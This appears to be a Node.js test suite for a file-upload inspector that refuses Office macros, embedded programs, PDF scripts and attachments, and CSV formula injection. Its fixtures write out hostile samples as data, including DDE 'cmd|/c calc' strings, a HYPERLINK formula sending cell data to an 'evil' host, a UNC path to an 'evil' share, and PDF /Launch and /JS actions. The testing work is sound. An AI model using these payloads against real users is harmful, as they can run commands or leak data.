/** Every sample is a file a reader would open; the verdict is the refusal code, or "ok". */
const { test } = require("node:test");
const assert = require("node:assert/strict");
const fs = require("fs");
const os = require("os");
const path = require("path");
const zlib = require("zlib");
const { setup } = require("./helpers/harness.js");

const env = setup();
const files = require("./helpers/files.js");
const { inspectFile } = require(path.join(env.src, "utils/documentInspector.js"));
const { loadWeb } = require("./helpers/web.js");
// The new app reads files in pieces from storage. It must judge every sample exactly as today's app does.
const next = loadWeb("server/core/inspect/index.ts");
const inspectNext = async (bytes, ext, trusted) => next.inspectFile({ size: bytes.length, read: async (at, length) => bytes.subarray(at, at + Math.max(0, length)) }, ext, trusted);
const agree = async (old, bytes, ext, trusted = false) => {
  if (!next) return old;
  const now = await inspectNext(bytes, ext, trusted).then((waived) => waived || "ok", (error) => { if (!error.code) throw error; return trusted ? `refused: ${error.code}` : error.code; });
  assert.equal(now, old, `the new app says "${now}" about a .${ext} file, today's app "${old}"`);
  return old;
};

const verdict = async (ext, bytes) => agree(await verdictToday(ext, bytes), bytes, ext);
const verdictToday = async (ext, bytes) => {
  const file = path.join(os.tmpdir(), `inspect-${process.pid}-${Math.random().toString(36).slice(2)}.${ext}`);
  fs.writeFileSync(file, bytes);
  try {
    await inspectFile(file, ext);
    return "ok";
  } catch (error) {
    if (!error.code) throw error;
    return error.code;
  } finally {
    fs.rmSync(file, { force: true });
  }
};
const check = async (samples) => {
  const got = {};
  const want = {};
  for (const [name, [expected, bytes]] of Object.entries(samples)) {
    want[name] = expected;
    got[name] = await verdict(name.split(".").pop(), bytes);
  }
  assert.deepEqual(got, want);
};
const csv = (text) => Buffer.from(text, "utf8");

test("old Word, Excel and PowerPoint: macros, programs, packages and passwords are refused", async () => {
  const vbaProject = files.compound({ "VBA/_VBA_PROJECT": "v", PROJECT: "p" });
  const workbookObject = files.compound({ Workbook: files.workbook() });
  const packageObject = files.compound({ "\u0001Ole10Native": "MZ" });
  await check({
    "plain.doc": ["ok", files.doc()],
    "long.doc": ["ok", files.doc({ Data: Buffer.alloc(20000, 1) })],
    "mentions-macros.doc": ["ok", files.doc({ Data: Buffer.from("_VBA_PROJECT", "utf16le") })],
    "macro.doc": ["macros", files.doc({ "Macros/VBA/dir": "v" })],
    "package.doc": ["embedded", files.doc({ "ObjectPool/_1/\u0001Ole10Native": "MZ" })],
    "password.doc": ["encrypted", files.doc({}, 0x0100)],
    "not-word.doc": ["signature", files.compound({ Other: "x" })],
    "broken.doc": ["corrupt", files.doc().subarray(0, 700)],

    "plain.xls": ["ok", files.xls()],
    "macro-sheet.xls": ["macros", files.xls(1)],
    "vba-module.xls": ["macros", files.xls(6)],
    "vba-project.xls": ["macros", files.xls(0, [], { "_VBA_PROJECT_CUR/VBA/dir": "v" })],
    "password.xls": ["encrypted", files.xls(0, [files.biff(0x002f, Buffer.alloc(6))])],
    "embedded-macro-sheet.xls": ["macros", files.xls(0, [], { "MBD01/Workbook": files.workbook(1) })],

    "plain.ppt": ["ok", files.ppt()],
    "next-slide-button.ppt": ["ok", files.ppt([files.clickAction(3), files.vbaInfo(0)])],
    "embedded-chart.ppt": ["ok", files.ppt([files.storedObject(workbookObject)])],
    "runs-macro.ppt": ["macros", files.ppt([files.clickAction(1)])],
    "runs-program.ppt": ["macros", files.ppt([files.clickAction(2)])],
    "has-macros-flag.ppt": ["macros", files.ppt([files.vbaInfo(1)])],
    "packed-vba.ppt": ["macros", files.ppt([files.storedObject(vbaProject)])],
    "raw-vba.ppt": ["macros", files.ppt([files.storedObject(vbaProject, true)])],
    "packed-package.ppt": ["embedded", files.ppt([files.storedObject(packageObject)])],
    "password.ppt": ["encrypted", files.ppt([], 0xf3d1c4df)],
  });
});

test("embedded objects inside newer Office files are opened and checked", async () => {
  const slide = (action) => ({ name: "ppt/slides/slide1.xml", data: `<p:sld><a:hlinkClick r:id="" action="${action}"/></p:sld>` });
  const embedded = (data, name = "word/embeddings/oleObject1.bin") => files.docx([{ name, data }]);
  await check({
    "equation.docx": ["ok", embedded(files.compound({ "Equation Native": "e" }))],
    "chart-data.docx": ["ok", embedded(files.xlsx(), "word/embeddings/data.xlsx")],
    "package.docx": ["embedded", embedded(files.compound({ "\u0001Ole10Native": "MZ" }))],
    "vba-object.docx": ["macros", embedded(files.compound({ "Macros/VBA/dir": "v" }))],
    "macro-sheet-inside.docx": ["macros", embedded("PK", "word/embeddings/sheet.xlsm")],
    "next-slide.pptx": ["ok", files.office("ppt/presentation.xml", [slide("ppaction://hlinkshowjump?jump=nextslide")])],
    "runs-program.pptx": ["macros", files.office("ppt/presentation.xml", [slide("ppaction://program")])],
  });
});

test("a file packaged inside an Office document is judged by what it is", async () => {
  const object = (stream) => files.compound({ "\u0001Ole10Native": stream });
  const inDocx = (stream) => files.docx([{ name: "word/embeddings/oleObject1.bin", data: object(stream) }]);
  const inDoc = (stream) => files.doc({ "ObjectPool/_1/\u0001Ole10Native": stream });
  const inPpt = (stream) => files.ppt([files.storedObject(object(stream))]);
  const bitmap = Buffer.concat([Buffer.from([60, 0, 0, 0]), Buffer.from("BM"), Buffer.alloc(58)]);
  await check({
    "pdf-inside.docx": ["ok", inDocx(files.olePackage("notes.pdf"))],
    "picture.docx": ["ok", inDocx(bitmap)],
    "data-inside.doc": ["ok", inDoc(files.olePackage("readings.txt", { content: "x".repeat(9000) }))],
    "sheet-inside.ppt": ["ok", inPpt(files.olePackage("marks.xlsx"))],
    "program-inside.docx": ["embedded", inDocx(files.olePackage("setup.exe", { content: "MZ" }))],
    "script-inside.doc": ["embedded", inDoc(files.olePackage("run.vbs"))],
    "other-name.docx": ["embedded", inDocx(files.olePackage("notes.pdf", { unicodeName: "notes.scr" }))],
    "archive-inside.ppt": ["embedded", inPpt(files.olePackage("more.zip"))],
    "unreadable.docx": ["embedded", inDocx(Buffer.from([4, 0, 0, 0, 1, 2, 3, 4]))],
  });
});

test("PDF attachments are judged by their names; ordinary uses of /EF are left alone", async () => {
  const spec = (name, more = "") => `1 0 obj << /Type /Filespec /F (${name}) /UF (${name}) ${more}/EF << /F 2 0 R >> >> endobj `;
  const one = (text) => files.pdfWith(text);
  const utf16 = (name) => "FEFF" + Buffer.from(name, "utf16le").swap16().toString("hex");
  const packed = (name) => {
    const body = `5 0 6 90 << /Type /Filespec /F (${name}) /EF << /F 2 0 R >> >> << /Type /Page >>`;
    return one(files.pdfStream("/Type /ObjStm /N 2 /First 8 /Filter /FlateDecode", zlib.deflateSync(body)));
  };
  await check({
    "print-settings.pdf": ["ok", one(spec("Press Quality.joboptions"))],
    "data.pdf": ["ok", one(spec("invoice.xml", "/Desc (see <<notes>>) "))],
    "name-with-brackets.pdf": ["ok", one(spec("scan \\(1\\) >> final.pdf"))],
    "packed-data.pdf": ["ok", packed("data.csv")],
    "font-named-EF.pdf": ["ok", one("1 0 obj << /Font << /EF 12 0 R /F 13 0 R >> >> endobj")],
    "style-named-EF.pdf": ["ok", one("1 0 obj << /ClassMap << /EF << /O /Layout >> >> >> endobj")],
    "program.pdf": ["embedded", one(spec("setup.exe"))],
    "double-extension.pdf": ["embedded", one(spec("notes.pdf.js"))],
    "trailing-dot.pdf": ["embedded", one(spec("run.EXE. "))],
    "octal-dot.pdf": ["embedded", one(spec("setup\\056exe"))],
    "brackets-program.pdf": ["embedded", one(spec("a >> b \\) (1).bat"))],
    "second-name.pdf": ["embedded", one(`1 0 obj << /F (notes.txt) /UF <${utf16("notes.hta")}> /EF << /F 2 0 R >> >> endobj`)],
    "indirect-ef.pdf": ["embedded", one("1 0 obj << /F (a.cmd) /EF 3 0 R >> endobj")],
    "indirect-name.pdf": ["embedded", one("1 0 obj << /Type /Filespec /F 9 0 R /EF << /F 2 0 R >> >> endobj")],
    "no-name.pdf": ["embedded", one("1 0 obj << /Type /Filespec /EF << /F 2 0 R >> >> endobj")],
    "packed-program.pdf": ["embedded", packed("tool.msi")],
    "locked-attachment.pdf": ["encrypted", files.pdfWith(spec("data.txt"), "trailer << /Encrypt 3 0 R >>")],
  });
});

test("an attachment is judged wherever it falls across the 1 MB read boundaries", async () => {
  const MB = 1024 * 1024;
  const at = (offset, name) =>
    files.pdfWith(
      files.pdfStream("", Buffer.alloc(offset - 64, 0x41)),
      `1 0 obj << /Type /Filespec /F (${name}) /EF << /F 2 0 R >> >> endobj `,
      " ".repeat(40 * 1024),
    );
  for (const offset of [MB - 40000, MB - 16500, MB - 16384, MB - 16200, MB - 60, MB - 20, MB + 40, MB + 4096, 2 * MB - 16384]) {
    assert.equal(await verdict("pdf", at(offset, "lecture.txt")), "ok", `data at ${offset}`);
    assert.equal(await verdict("pdf", at(offset, "lecture.exe")), "embedded", `program at ${offset}`);
  }
});

test("a PDF built to make the attachment check grind is refused quickly", async () => {
  const started = Date.now();
  assert.equal(await verdict("pdf", files.pdfWith("<< /EF 1 0 R ( ".repeat(150000))), "uninspectable");
  assert.ok(Date.now() - started < 10000, `took ${Date.now() - started} ms`);
});

test("a trusted upload waives only the rules that can misfire", async () => {
  const trusted = async (ext, bytes) => agree(await trustedToday(ext, bytes), bytes, ext, true);
  const trustedToday = async (ext, bytes) => {
    const file = path.join(os.tmpdir(), `trusted-${process.pid}-${Math.random().toString(36).slice(2)}.${ext}`);
    fs.writeFileSync(file, bytes);
    try {
      return (await inspectFile(file, ext, { trusted: true })) || "ok";
    } catch (error) {
      return `refused: ${error.code}`;
    } finally {
      fs.rmSync(file, { force: true });
    }
  };
  assert.equal(await trusted("pdf", files.pdf("clean")), "ok");
  assert.equal(await trusted("pdf", files.pdfWith("1 0 obj << /JS (x) >> endobj")), "script");
  assert.equal(await trusted("pdf", Buffer.from("%PDF-1.7\ncut off")), "refused: corrupt");
  assert.equal(await trusted("csv", csv("a\n=1+1\n")), "formula");
  assert.equal(await trusted("csv", Buffer.from("a\0=1+1\n")), "refused: binary");
  assert.equal(await trusted("ppt", files.ppt([files.clickAction(2)])), "refused: macros");
});

test("CSV formulas are refused; everyday medical text is not", async () => {
  const wide = (text) => Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from(text, "utf16le")]);
  const padding = "a,b\n".repeat(262143); // puts the next cell across the 1 MB read boundary
  await check({
    "results.csv": ["ok", csv('name,hiv,change,phone\nAli,+ve,-5.3,+964 (770) 123-4567\nSara,-ve,"-1,200",@ali\n')],
    "prose.csv": ["ok", csv('note,when\n"- rest, then review"\n+ve | -ve\nx=2 is fine mid-cell\n-Paracetamol (500mg)\n- patient on call (night),x\n+ve (mild),call (day)\n"- review; then, on call (ward)"\n')],
    "equals.csv": ["formula", csv("a,b\n1,=1+1\n")],
    "quoted.csv": ["formula", csv('a\n"=HYPERLINK(""http://evil/?""&A1,""x"")"\n')],
    "semicolon.csv": ["formula", csv("a;b\n1; =cmd|'/c calc'!A0\n")],
    "tab.csv": ["formula", csv("a\tb\n1\t=A1\n")],
    "dde-plus.csv": ["formula", csv("a\n+cmd|' /C calc'!A0\n")],
    "dde-minus.csv": ["formula", csv("a\n-2+3+cmd|' /C calc'!A0\n")],
    "function.csv": ["formula", csv("a\n@WEBSERVICE(A1)\n")],
    "network.csv": ["formula", csv("a\n+'\\\\evil\\share\\[x.xlsx]S'!A1\n")],
    "full-width.csv": ["formula", csv("a\n\uff1d1+1\n")],
    "utf16.csv": ["formula", wide("a,b\r\n1,=1+1\r\n")],
    "separator.csv": ["formula", csv("sep=|\na|=1+1\n")],
    "sylk.csv": ["formula", csv("ID;P\nC;X1;Y1;K1\n")],
    "bracketed-dde.csv": ["formula", csv("a\n+SUM(1,cmd|'/c calc'!A0)\n")],
    "nested-function.csv": ["formula", csv("a\n+1+HYPERLINK(A1)\n")],
    "padded.csv": ["formula", csv(`${padding.slice(0, -8)}x,${" ".repeat(2000)}=1+1\n`)],
    "boundary.csv": ["formula", csv(`${padding}x,=1+1\n`)],
    "last-line.csv": ["formula", csv(`${padding}${padding}=1+1`)],
  });
});

test("PDF scripts, launch actions, forms that script and unnamed attachments are refused", async () => {
  const actions = "5 0 6 40 << /S /JavaScript /JS (app.alert(1)) >> << /Type /Page >>";
  const harmless = "5 0 6 90 << /S /URI /URI (https://example.org/docs/JavaScript/Launch) >> << /Type /Page >>";
  const objstm = (body, extra = "/Filter /FlateDecode", data = zlib.deflateSync(body)) => files.pdfStream(`/Type /ObjStm /N 2 /First 8 ${extra}`, data);
  const encrypt = "trailer << /Encrypt 3 0 R >>";
  const outline = "1 0 obj << /Type /Outlines /First 2 0 R >> endobj 2 0 obj << /Title (Bloodstream)\n>> endobj";
  await check({
    "signed.pdf": ["ok", files.pdfWith("1 0 obj << /Filter /Adobe.PPKLite /Type /Sig >> endobj ", objstm(harmless))],
    "bookmarks.pdf": ["ok", files.pdfWith(outline)],
    "space-after-stream.pdf": ["script", files.pdfWith(`9 0 obj << /Type /ObjStm /N 2 /First 8 >> stream  \n${actions}\nendstream endobj`)],
    "no-type-packed.pdf": ["uninspectable", files.pdfWith(files.pdfStream("/N 2 /First 8 /Filter /ASCIIHexDecode", "35 20 30"))],
    "two-filters.pdf": ["uninspectable", files.pdfWith(objstm(actions, "/Filter [/FlateDecode /ASCIIHexDecode]", zlib.deflateSync("35 20 30 20")))],
    "padded-value.pdf": ["uninspectable", files.pdfWith(`1 0 obj << /JS${" ".repeat(9000)}(x) >> endobj`)],
    "commented-reference.pdf": ["script", files.pdfWith("1 0 obj << /JS 2 %x\n 0 R >> endobj")],
    "padded-end.pdf": ["ok", files.pdf("padded", 3 * 1024 * 1024)],
    "link.pdf": ["ok", files.pdfWith("1 0 obj << /S /URI /URI (https://developer.mozilla.org/en-US/docs/Web/JavaScript) >> endobj")],
    "open-at-page.pdf": ["ok", files.pdfWith("1 0 obj << /OpenAction [3 0 R /Fit] /S /GoTo >> endobj")],
    "packed.pdf": ["ok", files.pdfWith(objstm(harmless))],
    "image.pdf": ["ok", files.pdfWith(files.pdfStream("/Subtype /Image /Filter /DCTDecode", Buffer.from([0xff, 0xd8, 0xff, 0xe0, 1, 2, 3])))],
    "password-plain.pdf": ["ok", files.pdfWith("1 0 obj << /Type /Catalog >> endobj", encrypt)],
    "script.pdf": ["script", files.pdfWith("1 0 obj << /S /JavaScript /JS (app.alert(1)) >> endobj")],
    "script-ref.pdf": ["script", files.pdfWith("1 0 obj << /JS 2 0 R >> endobj")],
    "script-hex.pdf": ["script", files.pdfWith("1 0 obj << /JS <616c657274> >> endobj")],
    "escaped.pdf": ["script", files.pdfWith("1 0 obj << /S /J#61vaScript /J#53 (x) >> endobj")],
    "comments.pdf": ["script", files.pdfWith("1 0 obj << /JS % note\n %more\n (x) >> endobj")],
    "launch.pdf": ["script", files.pdfWith("1 0 obj << /S /Launch /F (calc.exe) >> endobj")],
    "launch-indirect.pdf": ["script", files.pdfWith("1 0 obj << /S 2 0 R >> endobj 2 0 obj /Launch endobj")],
    "xfa.pdf": ["script", files.pdfWith("1 0 obj << /XFA [ (template) 2 0 R ] >> endobj")],
    "flash.pdf": ["script", files.pdfWith("1 0 obj << /Subtype /RichMedia >> endobj")],
    "attachment.pdf": ["embedded", files.pdfWith("1 0 obj << /Type /Filespec /EF << /F 2 0 R >> >> endobj")],
    "packed-script.pdf": ["script", files.pdfWith(objstm(actions))],
    "undeclared-packed-script.pdf": ["script", files.pdfWith(files.pdfStream("/Type 7 0 R /Filter /FlateDecode", zlib.deflateSync(actions)))],
    "after-long-stream.pdf": ["script", files.pdfWith(files.pdfStream("", Buffer.alloc(3 * 1024 * 1024, 0x41)), objstm(actions))],
    "hidden-encoding.pdf": ["uninspectable", files.pdfWith(objstm(actions, "/Filter /ASCIIHexDecode", Buffer.from(Buffer.from(actions).toString("hex"))))],
    "predictor.pdf": ["uninspectable", files.pdfWith(objstm(actions, "/Filter /FlateDecode /DecodeParms << /Predictor 12 >>"))],
    "password-packed.pdf": ["encrypted", files.pdfWith(objstm(actions, "/Filter /FlateDecode", Buffer.from([9, 200, 31, 77, 5, 250, 13, 99])), encrypt)],
  });
});
